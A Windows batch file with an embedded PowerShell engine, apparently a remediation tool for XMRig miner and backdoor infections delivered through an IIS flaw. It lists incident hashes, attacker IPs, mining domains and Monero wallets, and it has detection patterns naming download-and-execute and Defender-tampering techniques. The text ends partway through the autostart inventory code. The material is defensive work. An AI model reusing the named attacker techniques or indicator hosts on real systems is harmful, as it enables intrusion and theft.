@echo off
rem ======================================================================
rem  Webdade-Miner-Remediation.bat  v1.5.3
rem  XMRig / NemesIIS (CVE-2026-142748) cleanup and patching tool.
rem
rem  Double-click: asks for Administrator (UAC), runs a self-test on
rem  harmless fixtures and, only if it passes, runs the full job:
rem  evidence, stop+disable IIS, quarantine confirmed miner files, remove
rem  their autostart, install the security fixes, re-scan, report.
rem  It never reboots and never deletes files (quarantine only).
rem
rem  Other modes (elevated cmd):
rem    /audit      read-only inspection and report
rem    /apply      same as double-click without the self-test
rem                options: /keepiis  /nopatch  /keepsuspicious  /keepaccounts
rem                /apply also quarantines SUSPICIOUS (unconfirmed) files, removes known
rem                attacker artefacts and disables recently set non-built-in admin accounts.
rem    /verify     recheck after reboot (did it come back? fixes installed?)
rem    /enableiis  restore IIS after the fix is installed and the server rebooted
rem    /selftest   logic test on harmless fixtures only
rem  Reports: C:\ProgramData\Webdade-IR\Reports\
rem  Exit codes: 0 none found, 1 suspicious, 2 confirmed, 3 incomplete,
rem    4 cleanup incomplete, 5 needs admin, 6 self-test failed,
rem    7 unsafe report folder, 8 PowerShell too old, 64 bad argument
rem ======================================================================
setlocal DisableDelayedExpansion
set "WD_SELF=%~f0"
set "WD_ARGS=%*"
set "WD_PAUSE=0"
if not defined WD_ARGS set "WD_ARGS=/auto"
echo %WD_ARGS% | find /i "/auto" >nul
if not errorlevel 1 set "WD_PAUSE=1"
set "WD_PS=%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe"
if exist "%SystemRoot%\Sysnative\WindowsPowerShell\v1.0\powershell.exe" set "WD_PS=%SystemRoot%\Sysnative\WindowsPowerShell\v1.0\powershell.exe"
if not exist "%WD_PS%" goto :nops
fltmc >nul 2>&1
if not errorlevel 1 goto :run
echo %WD_ARGS% | find /i "/elevated" >nul
if not errorlevel 1 goto :noadmin
if "%WD_PAUSE%"=="0" goto :noadmin
echo Requesting Administrator rights...
"%WD_PS%" -NoProfile -Command "Start-Process -FilePath $env:WD_SELF -ArgumentList ($env:WD_ARGS + ' /elevated') -Verb RunAs"
if errorlevel 1 goto :noadmin
exit /b 0
:noadmin
echo Administrator rights are required. Right-click the file and choose "Run as administrator".
if "%WD_PAUSE%"=="1" pause
exit /b 5
:nops
echo Windows PowerShell was not found on this system. Nothing was changed.
if "%WD_PAUSE%"=="1" pause
exit /b 8
:run
"%WD_PS%" -NoLogo -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "$s=[IO.File]::ReadAllText($env:WD_SELF); $m='#<'+'#PS_BEGIN#>'; $i=$s.IndexOf($m); if($i -lt 0){Write-Host 'Embedded engine not found'; exit 70}; Invoke-Expression $s.Substring($i)"
set "RC=%ERRORLEVEL%"
echo.
echo Webdade-Miner-Remediation finished with exit code %RC%
echo Reports: C:\ProgramData\Webdade-IR\Reports\
if "%WD_PAUSE%"=="1" pause
endlocal & exit /b %RC%
#<#PS_BEGIN#>
# ======================================================================
#  Webdade-Miner-Remediation  -  PowerShell engine (embedded in the .bat)
#  Modes: /audit (default) | /apply [/nopatch] | /verify | /selftest
#  Read-only unless /apply. Never executes suspect files and never
#  connects to indicator endpoints.
# ======================================================================
$ErrorActionPreference = 'Continue'
Set-StrictMode -Off
$ScriptVersion = '1.5.3'
$RunStart = Get-Date
$RunId = $RunStart.ToUniversalTime().ToString('yyyyMMddTHHmmssZ')

if ($PSVersionTable.PSVersion.Major -lt 3) { Write-Host "This tool needs Windows PowerShell 3.0 or later (found $($PSVersionTable.PSVersion)). Nothing was changed."; [Environment]::Exit(8) }
if (-not (Get-Command Get-FileHash -ErrorAction SilentlyContinue)) {
    function Get-FileHash { param([string]$LiteralPath,[string]$Path,[string]$Algorithm='SHA256')
        $f = $(if ($LiteralPath) { $LiteralPath } else { $Path })
        $fs = [IO.File]::Open($f,[IO.FileMode]::Open,[IO.FileAccess]::Read,([IO.FileShare]::ReadWrite -bor [IO.FileShare]::Delete))
        try { $sha = [Security.Cryptography.SHA256]::Create(); $h = ([BitConverter]::ToString($sha.ComputeHash($fs))).Replace('-','') } finally { $fs.Close() }
        return [pscustomobject]@{ Hash=$h; Path=$f; Algorithm='SHA256' } }
}
$OsBuild = [Environment]::OSVersion.Version.Build
# ---------------- argument parsing ----------------
$Mode = 'audit'; $NoPatch = $false; $KeepIis = $false; $KeepSuspicious = $false; $KeepAccounts = $false
$argv = @(); if ($env:WD_ARGS) { $argv = @($env:WD_ARGS -split '\s+' | Where-Object { $_ }) }
foreach ($a in $argv) {
    switch -regex ($a) {
        '^[/-]audit$'    { $Mode = 'audit' }
        '^[/-]apply$'    { $Mode = 'apply' }
        '^[/-]verify$'   { $Mode = 'verify' }
        '^[/-]selftest$' { $Mode = 'selftest' }
        '^[/-]auto$'     { $Mode = 'auto' }
        '^[/-]enableiis$' { $Mode = 'enableiis' }
        '^[/-]keepiis$'  { $KeepIis = $true }
        '^[/-]keepsuspicious$' { $KeepSuspicious = $true }
        '^[/-]keepaccounts$' { $KeepAccounts = $true }
        '^[/-]elevated$' { }
        '^[/-]nopatch$'  { $NoPatch = $true }
        '^[/-](\?|h|help)$' { $Mode = 'help' }
        default { Write-Host "Unknown argument: $a  (use /audit, /apply, /verify, /selftest, /nopatch, /keepiis, /keepsuspicious, /keepaccounts)"; [Environment]::Exit(64) }
    }
}
if ($Mode -eq 'help') {
    Write-Host 'Webdade-Miner-Remediation.bat [/audit | /apply [/nopatch] | /verify | /selftest]'
    Write-Host '  /audit    (default) read-only inspection and local report'
    Write-Host '  /apply    admin only: evidence, quarantine confirmed items, remove confirmed persistence, Defender scan, install fixes (no reboot)'
    Write-Host '  /verify   recheck after cleanup or reboot; reports return of the infection and patch state'
    Write-Host '  /selftest test detection and decision logic on harmless fixtures in %TEMP%'
    [Environment]::Exit(0)
}

# ---------------- verified incident indicators ----------------
# Source: forensic investigation of VPS "claude-lexa", 2026-12-13.
# Only hashes computed from files recovered on that host are listed.
$IncidentHashes = @(
    @{ Sha='29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa'; Size=2538496; Role='miner';      Desc='netsvc.exe (XMRig-based miner, fake Microsoft version info)' },
    @{ Sha='0d3f761873a729132988c52770e8aa379724e582bf37fc917c07e05bed1a7fa3'; Size=4494;    Role='miner-config'; Desc='config.json (XMRig pool configuration)' },
    @{ Sha='86b9bd1b521b244ae20241e35a7d1d6c5d90de30a8f4dff6d02ebe13d8a36154'; Size=3630080; Role='miner';      Desc='inetsvc.exe (XMRig-based miner)' },
    @{ Sha='f729f9feb59aa8b9edb1f81e7b4c5ebb3ee86e6bfe44ee0dc385c5c92e14a922'; Size=4704768; Role='miner';      Desc='RuntimeWorker.exe / WerSvcq5lx.exe (xmr-console 6.26.0, ran as ProfSvcif12.exe)' },
    @{ Sha='433ae49b206a8426dc5d540e78ba0efa8e71df58dc783f673dea93bf4daeb13a'; Size=6273024; Role='watchdog';   Desc='runtime-guard.exe (miner guard / restorer)' },
    @{ Sha='da339d7722057cc1dfeb8ad001ee6ac3e81912ccad40d09a32f3694e1fecc45f'; Size=30208;   Role='attacker-tool'; Desc='nmsclean.exe (attacker tool in C:\Runtime, function not verified)' },
    @{ Sha='30ae51075509e1a99bbc359b6316b41be173df6b481503704551fb22a565a6fe'; Size=878523;  Role='attacker-tool'; Desc='mlset.exe (downloaded and run by attacker, function not verified)' },
    @{ Sha='858d08c648ad2228798efb2b1eb7d0eb14edae6f5bc341740099a6cfaa3a8bcd'; Size=802;     Role='downloader'; Desc='dl_ps_webclient.bat (downloader + Defender exclusions)' },
    @{ Sha='f05000205273226995e5c4e1c7a2de5996b005caeb08fa332e9870f5ed09189f'; Size=253;     Role='downloader'; Desc='dl_certutil.bat (downloader)' },
    @{ Sha='6ccb7a9a113a3ce36f78d02c2136f43754d6b58b773008ec468753dabb107d3a'; Size=230;     Role='downloader'; Desc='dl_curl.bat (downloader)' },
    @{ Sha='12ceea40e73e2423514d1bbf08383cc7c5e5226213779469394fe9695db5d2e7'; Size=208;     Role='watchdog';   Desc='whsvc.bat (restarts w.exe)' },
    @{ Sha='52c637dda4d9ec754b8f054949e5f85126605e3ceda5078ed76237e204ce72fc'; Size=1533;    Role='watchdog';   Desc='edge.ps1 (restarts miner, kills competing processes)' },
    @{ Sha='19ee07eddc900e286839a28686fd28eb5977908c1cc9b51d574cafc9671843ae'; Size=1108;    Role='launcher';   Desc='launch.bat (unpacks and starts runtime-guard)' },
    @{ Sha='769b0a11100ec7732ef47ec76b6e6d9d06465cd7a0cc4c4d131e8e7b88893ecd'; Size=97;      Role='launcher';   Desc='nc.bat (runs nmsclean.exe)' },
    @{ Sha='65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a'; Size=43520;   Role='backdoor';   Desc='nms_stage.exe (access stager: local accounts, firewall/WinRM/RDP rules, ACL changes, reports to 193.239.166.54)' },
    @{ Sha='67955775c57cd6e9ea731cf18e28a1de4a690f7a003eff0bb489233026941c09'; Size=355328;  Role='privesc';    Desc='KB2345.dat (SigmaPotato privilege-escalation tool, IIS app pool -> SYSTEM)' },
    @{ Sha='de2282e3aa44d3876c1c242c98428bfb8c6c99d2143712afb2104621a8de1728'; Size=21221;   Role='backdoor';   Desc='Python remote-access backdoor in Temp\EdgeComponentStaging (C2 address read from an Ethereum contract; same file seen on two servers under different names)' },
    @{ Sha='6256c955f4f406ec5bdecdcb5f64c10bbb05981e23f58f3956760d8ca3b92938'; Size=3468288; Role='backdoor';   Desc='MyDaemon agent.exe (Telegram-controlled remote-access tool: keylogger, browser/Telegram/wallet theft, file encryption)' },
    @{ Sha='c733943d0dc5e72bd8a5c21ae9070e3865683a0ddd857034f75e63849d91373b'; Size=494;     Role='watchdog';   Desc='MyDaemon watchdog.cmd (restarts the miner every 5 seconds and calls report.ps1)' },
    @{ Sha='1dc1d2e8b0a8ff7f561ed80b160b88130b71cef2801cac832bb0e4d92a0deeb9'; Size=603;     Role='reporter';   Desc='MyDaemon report.ps1 (posts host name and miner log to 77.239.124.139:6477)' },
    @{ Sha='07db6df978a40c66d8c4a0c43d99722b652f21b9191262164f4b73d389293553'; Size=14186;   Role='miner-config'; Desc='MyDaemon config.json (XMRig pool configuration)' },
    @{ Sha='ba1e190e87d89ff7943cca039f357ca8e7c37255d51accf49393e2f9119dec04'; Size=1709568; Role='miner';      Desc='lsma22.exe (miner in C:\Windows\inf\aspnet, started by scheduled task \oka; seen on three servers)' },
    @{ Sha='bcf00e3c9b34a6267388a692033ed8b558dfa906afdfb1859e47750cff9d1b61'; Size=257536;  Role='attacker-tool'; Desc='svcms.exe (internet-wide port scanner in C:\Windows\debug)' },
    @{ Sha='05efc4b0d57b9210a4df641387c4b79c7f4d0c95a80dccd738646449485be975'; Size=5535744; Role='watchdog';   Desc='worker.exe (service "worker" in C:\Windows\debug, launches svcms.exe)' }
)
$IocIPs      = @('130.12.182.25','180.71.194.241','104.243.43.115','193.239.166.54','77.239.124.139','176.65.132.97','64.89.163.174','49.249.214.46')
$IocDomains  = @('supportxmr.com','monero.herominers.com','ultimatesoft.net','financenetway.com','proudly-navigate-george-beth.trycloudflare.com','feed-photograph-cuisine-insured.trycloudflare.com')
$IocStrings  = @('8BKB5767ct7iZwGffgmB9HQAA1WtBXh2Nimgsq7vxskT5fwjbePKbbvLRYaTBTpvZRRVt4AaaxNxDZqkiCHu8cNK1pPg9jn','3024601841','130.12.182.25','180.71.194.241','104.243.43.115','193.239.166.54','77.239.124.139','176.65.132.97','64.89.163.174','83SduY9kRm63crc7sgeNkXXKyTDvdQttc1FozgLKUNFtQPGMUn7WUnqBRNHW6pjUQNfag3QPQWpNN3hS8NX9DDwBS61h9Rv','49.249.214.46','41wx2Pv3FzfRvX11jQgzM4bRbgvr6GViRXCKkHhXhLVQ64mgUR5ks4CEzHx8zqUJ8MgsWwTaWiS3uiZbCgJQnNXoB19mGtr')
$IocDefenderExclusions = @('C:\ProgramData\WinHost','w.exe')   # added by dl_ps_webclient.bat
# Lead names: weak hints only, never sufficient for action.
$LeadNames = @('mydaemon','netsvc','inetsvc','wnetsvc','winhost','runtime-guard','runtimeworker','profsvcif','wersvcq','edge.ps1','whsvc','mlset','w.exe','nmsclean','xmrig','xmr-console')
$PoolPorts   = @(1111,3333,3334,3335,5555,7777,10128,10343,14433,14444,20128,45560,45700)

# ---------------- globals ----------------
$IRRoot   = Join-Path $env:ProgramData 'Webdade-IR'
$RepDir   = Join-Path $IRRoot 'Reports'
$StateFile= Join-Path $IRRoot 'state.json'
$script:Coverage = New-Object System.Collections.ArrayList
$script:Actions  = New-Object System.Collections.ArrayList
$script:Failures = New-Object System.Collections.ArrayList
function Add-Coverage($check,$status,$detail) { [void]$script:Coverage.Add([pscustomobject]@{Check=$check;Status=$status;Detail=$detail}) }
function Add-Action($what,$target,$result,$detail) { [void]$script:Actions.Add([pscustomobject]@{TimeUtc=(Get-Date).ToUniversalTime().ToString('s');Action=$what;Target=$target;Result=$result;Detail=$detail}); if ($result -match 'FAIL|SKIP-UNSAFE') { [void]$script:Failures.Add("$what $target : $detail") } }
function Test-Admin { try { $p=New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent()); return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch { return $false } }
function Utc($d) { if ($d) { try { return ([datetime]$d).ToUniversalTime().ToString('yyyy-MM-dd HH:mm:ss') + 'Z' } catch {} } return '' }

function Normalize-Path([string]$p) {
    if (-not $p) { return $null }
    $p = [Environment]::ExpandEnvironmentVariables($p.Trim().Trim('"').Trim("'"))
    if ($p -match '^\\\\\?\\') { $p = $p.Substring(4) }
    if ($p -notmatch '^(?i)[a-z]:\\') { return $null }
    try { return [IO.Path]::GetFullPath($p) } catch { return $null }
}
function Get-PathsFromText([string]$t) {
    $out = New-Object System.Collections.ArrayList
    if (-not $t) { return @() }
    $e = [Environment]::ExpandEnvironmentVariables($t)
    $rx = '(?i)[a-z]:\\[^"''<>|*?\r\n]*?\.(?:exe|dll|bat|cmd|ps1|psm1|vbs|vbe|js|jse|wsf|hta|scr|com|json|lnk)(?=$|[\s"'',;)|&>])'
    foreach ($m in [regex]::Matches($e, $rx)) { $n = Normalize-Path $m.Value; if ($n -and -not $out.Contains($n)) { [void]$out.Add($n) } }
    return @($out)
}
function Test-UnderWindows([string]$p) {
    $w = $env:windir.TrimEnd('\') + '\'
    return ($p -and $p.StartsWith($w,'OrdinalIgnoreCase') -and -not $p.StartsWith($w+'Temp\','OrdinalIgnoreCase'))
}
function Test-UnderProgramFiles([string]$p) {
    foreach ($r in @($env:ProgramFiles, ${env:ProgramFiles(x86)})) { if ($r -and $p -and $p.StartsWith($r.TrimEnd('\')+'\','OrdinalIgnoreCase')) { return $true } }
    return $false
}
function Test-OddWindowsPath([string]$p) {
    # true for an executable under %windir% that is NOT in one of the folders Windows itself runs programs from
    if (-not (Test-UnderWindows $p)) { return $false }
    $rel = $p.Substring($env:windir.TrimEnd('\').Length + 1)
    if ($rel.IndexOf('\') -lt 0) { return $false }
    return ($rel -notmatch '(?i)^(System32|SysWOW64|WinSxS|Microsoft\.NET|SystemApps|servicing|SoftwareDistribution|ImmersiveControlPanel|assembly|Installer|CCM|SystemResources|ShellExperiences|ShellComponents|UUS|Boot|Speech|Speech_OneCore|PrintDialog|BitLockerDiscoveryVolumeContents)\\')
}
function Test-SharedDir([string]$d) {
    if (-not $d) { return $true }
    $d = $d.TrimEnd('\')
    if ($d.Length -le 2) { return $true }
    if ($d -ieq $env:ProgramData.TrimEnd('\') -or $d -ieq (Join-Path $env:windir 'Temp') -or (Test-UnderWindows ($d + '\'))) { return $true }
    return ($d -match '(?i)\\Users\\[^\\]+(\\(Desktop|Downloads|Documents|AppData\\Local\\Temp))?$' -or $d -match '(?i)\\inetpub\\wwwroot$' -or $d -match '(?i)^[a-z]:\\Users$')
}
function Test-PrivateIP([string]$ip) {
    return ($ip -match '^(10\.|127\.|169\.254\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|::1$|fe80:|0\.0\.0\.0|::$)')
}
$CriticalProcNames = @('system','idle','smss.exe','csrss.exe','wininit.exe','winlogon.exe','services.exe','lsass.exe','svchost.exe','w3wp.exe','explorer.exe','dwm.exe','spoolsv.exe','msmpeng.exe','trustedinstaller.exe','fontdrvhost.exe','lsaiso.exe','registry','memory compression')
$ScriptHosts = @('powershell.exe','pwsh.exe','cmd.exe','wscript.exe','cscript.exe','mshta.exe','rundll32.exe','regsvr32.exe','conhost.exe')

# ---------------- compiled helper (parallel drive sweep, fast IIS log scan); falls back to PowerShell ----------------
$script:Fast = $false
$FastSrc = @'
using System; using System.IO; using System.Text; using System.Collections.Generic; using System.Collections.Concurrent;
using System.Threading; using System.Threading.Tasks; using System.Security.Cryptography;
public static class WdFast {
  static long _seen, _hashed, _errs; static int _samples; static HashSet<long> _sizes; static string[] _ex; static ConcurrentQueue<string> _out;
  static bool Excluded(string dir) { string d = dir.TrimEnd('\\') + "\\"; for (int i = 0; i < _ex.Length; i++) { if (d.StartsWith(_ex[i], StringComparison.OrdinalIgnoreCase)) return true; } return false; }
  static string Sha(string path) {
    using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete, 1 << 20))
    using (SHA256 sha = SHA256.Create()) { return BitConverter.ToString(sha.ComputeHash(fs)).Replace("-", "").ToLowerInvariant(); }
  }
  static void Err(string msg) { Interlocked.Increment(ref _errs); if (Interlocked.Increment(ref _samples) <= 25) _out.Enqueue("E|" + msg); }
  static void ScanDir(string dir, List<string> subdirs) {
    if (Excluded(dir)) return;
    try {
      foreach (FileSystemInfo e in new DirectoryInfo(dir).EnumerateFileSystemInfos()) {
        DirectoryInfo di = e as DirectoryInfo;
        if (di != null) { if ((di.Attributes & FileAttributes.ReparsePoint) == 0) subdirs.Add(di.FullName); continue; }
        FileInfo fi = e as FileInfo; if (fi == null) continue;
        Interlocked.Increment(ref _seen);
        long len; try { len = fi.Length; } catch (Exception) { continue; }
        if (_sizes.Contains(len)) {
          Interlocked.Increment(ref _hashed);
          try { _out.Enqueue("H|" + Sha(fi.FullName) + "|" + fi.FullName); } catch (Exception ex) { Err("hash failed: " + fi.FullName + ": " + ex.Message); }
        }
      }
    } catch (Exception ex) { Err(dir + ": " + ex.Message); }
  }
  public static string[] Sweep(string[] roots, long[] sizes, string[] excludes, int threads) {
    _seen = 0; _hashed = 0; _errs = 0; _samples = 0; _sizes = new HashSet<long>(sizes); _ex = excludes ?? new string[0]; _out = new ConcurrentQueue<string>();
    List<string> level = new List<string>(roots);
    for (int depth = 0; depth < 2; depth++) { List<string> next = new List<string>(); foreach (string d in level) ScanDir(d, next); level = next; }
    ParallelOptions po = new ParallelOptions(); po.MaxDegreeOfParallelism = Math.Max(1, threads);
    Parallel.ForEach(level, po, delegate(string d) {
      Stack<string> st = new Stack<string>(); st.Push(d); List<string> subs = new List<string>();
      while (st.Count > 0) { subs.Clear(); ScanDir(st.Pop(), subs); for (int i = 0; i < subs.Count; i++) st.Push(subs[i]); }
    });
    _out.Enqueue("S|" + _seen + "|" + _hashed + "|" + _errs);
    return _out.ToArray();
  }
  public static string IisScan(string file) {
    int attempts = 0, succ = 0, iStatus = -1, iIp = -1; string first = "", last = ""; Dictionary<string, int> ips = new Dictionary<string, int>();
    StringComparison oic = StringComparison.OrdinalIgnoreCase;
    using (FileStream fs = new FileStream(file, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete, 1 << 16))
    using (StreamReader sr = new StreamReader(fs)) {
      string line;
      while ((line = sr.ReadLine()) != null) {
        if (line.Length == 0) continue;
        if (line[0] == '#') { if (line.StartsWith("#Fields:", StringComparison.Ordinal)) { string[] n = line.Substring(8).Trim().Split(' '); iStatus = Array.IndexOf(n, "sc-status"); iIp = Array.IndexOf(n, "c-ip"); } continue; }
        if (line.IndexOf("aspnet_webadmin", oic) < 0 && line.IndexOf("#If+P=0", oic) < 0 && line.IndexOf("NEMESIIS", oic) < 0 && line.IndexOf("Sub+R(__ctrl)", oic) < 0) continue;
        attempts++; string[] p = line.Split(' ');
        if (iStatus >= 0 && iStatus < p.Length && p[iStatus] == "200") {
          succ++; string ts = p[0] + " " + (p.Length > 1 ? p[1] : "") + "Z";
          if (first.Length == 0 || string.CompareOrdinal(ts, first) < 0) first = ts;
          if (string.CompareOrdinal(ts, last) > 0) last = ts;
          if (iIp >= 0 && iIp < p.Length) { int c; ips.TryGetValue(p[iIp], out c); ips[p[iIp]] = c + 1; }
        }
      }
    }
    StringBuilder sb = new StringBuilder(); foreach (KeyValuePair<string, int> kv in ips) { sb.Append(kv.Key).Append(',').Append(kv.Value).Append(';'); }
    return attempts + "|" + succ + "|" + first + "|" + last + "|" + sb.ToString();
  }
}
'@
function Initialize-Fast {
    if ($script:Fast) { return }
    try { if (-not ('WdFast' -as [type])) { Add-Type -TypeDefinition $FastSrc -Language CSharp -ErrorAction Stop }; $script:Fast = $true }
    catch { $script:Fast = $false; $script:FastError = $_.Exception.Message }
}

# ---------------- static content analysis (reads bytes, never executes) ----------------
$RxMiner = @('WinRing0\.pdb','_MSR_DRIVER','stratum\+(?:tcp|ssl|tls)://','"donate-level"\s*:','--donate-level','"randomx"\s*:','\brx/0\b','cryptonight','xmrig','nicehash','"pools"\s*:\s*\[',
             '(?:supportxmr|nanopool|moneroocean|hashvault|minexmr|c3pool|2miners|herominers|unmineable|f2pool|xmrpool|kryptex)\.',
             '(?<![0-9A-Za-z])[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}(?![0-9A-Za-z])')
$RxFetch = '(?i)(DownloadFile|DownloadString|DownloadData|Invoke-WebRequest|Invoke-RestMethod|\biwr\b|\birm\b|certutil(\.exe)?\s+-urlcache|\bcurl(\.exe)?\s+.*-o\b|Start-BitsTransfer|bitsadmin(\.exe)?\s+/transfer|Net\.WebClient)'
$RxExec  = '(?i)(\biex\b|Invoke-Expression|Start-Process|start\s+/b|start\s+""|-enc(odedcommand)?\s|FromBase64String|\|\s*iex|Reflection\.Assembly)'
$RxTamper= '(?i)(Add-MpPreference\s+.*-Exclusion(Path|Process|Extension)|MpCmdRun(\.exe)?\s+-AddExclusion|Set-MpPreference\s+.*-Disable\w+\s+\$?true|DisableRealtimeMonitoring)'
$RxWatchEnum = '(?i)(tasklist|Get-Process|Win32_Process)'
$RxWatchStart= '(?i)(Start-Process|start\s+/b|start\s+""|\bstart\s+\S+\.exe)'
$RxMinerCmd  = '(?i)(stratum\+|--donate-level|--coin[ =]|--algo[ =]|-a\s+rx|--randomx|--cpu-max-threads|--max-cpu-usage|\s-o\s+\S+:\d{2,5}\s.*\s-u\s)'
$RxHiddenHost= '(?i)(-w(indowstyle)?\s+h(idden)?\b|-enc(odedcommand)?\s|-ep\s+b(ypass)?\b|-executionpolicy\s+bypass)'

function Get-StaticIndicators([string]$path) {
    $r = [ordered]@{ Miner=@(); Downloader=$false; Tamper=$false; Watchdog=$false; Ioc=@(); Refs=@(); Error=$null; BytesRead=0 }
    try {
        $fs = [IO.File]::Open($path,[IO.FileMode]::Open,[IO.FileAccess]::Read,([IO.FileShare]::ReadWrite -bor [IO.FileShare]::Delete))
        try {
            $len = [int][Math]::Min($fs.Length, 16MB)
            $buf = New-Object byte[] $len; $read = 0
            while ($read -lt $len) { $n = $fs.Read($buf,$read,$len-$read); if ($n -le 0) { break }; $read += $n }
        } finally { $fs.Close() }
    } catch { $r.Error = $_.Exception.Message; return $r }
    $r.BytesRead = $read
    $t = [Text.Encoding]::ASCII.GetString($buf,0,$read) + "`n" + [Text.Encoding]::Unicode.GetString($buf,0,$read - ($read % 2))
    if ($t.Contains('#<#PS_BEGIN#>') -and $t.Contains('Webdade-Miner-Remediation')) { $r.Error = 'SELFCOPY'; return $r }
    foreach ($rx in $RxMiner) { if ([regex]::IsMatch($t,'(?i)'+$rx)) { $r.Miner += $rx } }
    if ([regex]::IsMatch($t,$RxFetch) -and [regex]::IsMatch($t,$RxExec)) { $r.Downloader = $true }
    if ([regex]::IsMatch($t,$RxTamper)) { $r.Tamper = $true }
    if ([regex]::IsMatch($t,$RxWatchEnum) -and [regex]::IsMatch($t,$RxWatchStart)) { $r.Watchdog = $true }
    foreach ($s in ($IocStrings + $IocDomains)) { if ($t.IndexOf($s,[StringComparison]::OrdinalIgnoreCase) -ge 0) { $r.Ioc += $s } }
    if ($read -le 1MB -and $path -match '(?i)\.(bat|cmd|ps1|psm1|vbs|vbe|js|jse|wsf|hta)$') { $r.Refs = @(Get-PathsFromText $t) }
    return $r
}

function Get-FileFacts([string]$p,[bool]$Light) {
    $f = [ordered]@{ Exists=$false; Size=$null; CreatedUtc=''; ModifiedUtc=''; Sha256=$null; Sig='Unknown'; Signer=''; Company=''; Description=''; OriginalName=''; Error=$null }
    try {
        $fi = New-Object IO.FileInfo($p)
        if (-not $fi.Exists) { return $f }
        $f.Exists=$true; $f.Size=$fi.Length; $f.CreatedUtc=Utc $fi.CreationTimeUtc; $f.ModifiedUtc=Utc $fi.LastWriteTimeUtc
        if ($Light) { $f.Sig='NotChecked'; return $f }
        try { $f.Sha256 = (Get-FileHash -LiteralPath $p -Algorithm SHA256 -ErrorAction Stop).Hash.ToLowerInvariant() } catch { $f.Error = 'hash: ' + $_.Exception.Message }
        try { $s = Get-AuthenticodeSignature -LiteralPath $p -ErrorAction Stop; $f.Sig = [string]$s.Status; if ($s.SignerCertificate) { $f.Signer = $s.SignerCertificate.Subject } } catch { $f.Sig = 'CheckFailed' }
        try { $v = $fi.VersionInfo; $f.Company=$v.CompanyName; $f.Description=$v.FileDescription; $f.OriginalName=$v.OriginalFilename } catch {}
    } catch { $f.Error = $_.Exception.Message }
    return $f
}

# ---------------- candidate model ----------------
function New-Ctx { return @{ Cands=@{}; Persist=New-Object System.Collections.ArrayList; HostEvidence=New-Object System.Collections.ArrayList; ProcLinks=New-Object System.Collections.ArrayList; ExcludeRoots=@() } }
function Add-Cand($ctx,[string]$path,[string]$source,[string]$cat,[string]$evidence) {
    $p = Normalize-Path $path; if (-not $p) { return $null }
    $k = $p.ToLowerInvariant()
    foreach ($x in $ctx.ExcludeRoots) { if ($k.StartsWith($x.ToLowerInvariant())) { return $null } }
    if (-not $ctx.Cands.ContainsKey($k)) {
        $ctx.Cands[$k] = [pscustomobject]@{ Path=$p; Sources=(New-Object System.Collections.ArrayList); Cats=@{}; Weak=(New-Object System.Collections.ArrayList); Evidence=(New-Object System.Collections.ArrayList);
            Facts=$null; HashMatch=$null; Static=$null; Protected=$false; Verdict='None'; Reason=''; Procs=(New-Object System.Collections.ArrayList); PersistRefs=(New-Object System.Collections.ArrayList); Exclusions=(New-Object System.Collections.ArrayList); DefenderThreat='' }
    }
    $c = $ctx.Cands[$k]
    if ($source -and -not $c.Sources.Contains($source)) { [void]$c.Sources.Add($source) }
    if ($cat) { $c.Cats[$cat] = $true }
    if ($evidence -and -not $c.Evidence.Contains($evidence)) { [void]$c.Evidence.Add($evidence) }
    return $c
}

# ---------------- collectors (real system) ----------------
function Get-ProcSnapshot {
    try { $p = @(Get-CimInstance Win32_Process -ErrorAction Stop | Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine,CreationDate)
          $noPath = @($p | Where-Object { $_.ProcessId -gt 4 -and -not $_.ExecutablePath }).Count
          if ($noPath -gt 15) { Add-Coverage 'Processes' 'Partial' "$noPath processes without readable path/command line (run as Administrator)" } else { Add-Coverage 'Processes' 'OK' "$($p.Count) processes" }
          return $p } catch { Add-Coverage 'Processes' 'Failed' $_.Exception.Message; return @() }
}
function Get-ConnSnapshot {
    if (-not (Get-Command Get-NetTCPConnection -ErrorAction SilentlyContinue)) { Add-Coverage 'Network connections' 'Unavailable' 'Get-NetTCPConnection not present on this Windows version'; return @() }
    try { $c = @(Get-NetTCPConnection -ErrorAction Stop | Where-Object { $_.State -in 'Established','SynSent' } | Select-Object OwningProcess,RemoteAddress,RemotePort,State)
          Add-Coverage 'Network connections' 'OK' "$($c.Count) active TCP connections"; return $c } catch { Add-Coverage 'Network connections' 'Failed' $_.Exception.Message; return @() }
}
function Get-PersistenceInventory {
    $list = New-Object System.Collections.ArrayList
    # Scheduled tasks
    if (-not (Get-Command Get-ScheduledTask -ErrorAction SilentlyContinue)) { Add-Coverage 'Scheduled tasks' 'Failed' 'Get-ScheduledTask not present on this Windows version - review tasks manually (schtasks /query /v)' } else {
    try {
        foreach ($t in @(Get-ScheduledTask -ErrorAction Stop)) {
            foreach ($a in @($t.Actions)) { if ($a.Execute) {
                [void]$list.Add([pscustomobject]@{ Type='ScheduledTask'; Name=($t.TaskPath + $t.TaskName); Command=(($a.Execute + ' ' + $a.Arguments).Trim()); State=[string]$t.State; Key=@{TaskPath=$t.TaskPath;TaskName=$t.TaskName} }) } }
        }
        Add-Coverage 'Scheduled tasks' 'OK' ''
    } catch { Add-Coverage 'Scheduled tasks' 'Failed' $_.Exception.Message } }
    # Services
    try {
        foreach ($s in @(Get-CimInstance Win32_Service -ErrorAction Stop)) {
            $cmd = $s.PathName
            $dll = (Get-ItemProperty -LiteralPath ("HKLM:\SYSTEM\CurrentControlSet\Services\" + $s.Name + "\Parameters") -Name ServiceDll -ErrorAction SilentlyContinue).ServiceDll; if ($dll) { $cmd = "$cmd ; ServiceDll=$dll" }
            [void]$list.Add([pscustomobject]@{ Type='Service'; Name=$s.Name; Command=$cmd; State=("$($s.State)/$($s.StartMode)"); Key=@{Name=$s.Name;ProcessId=$s.ProcessId} })
        }
        Add-Coverage 'Services' 'OK' ''
    } catch { Add-Coverage 'Services' 'Failed' $_.Exception.Message }
    # Run keys and other autostart registry values
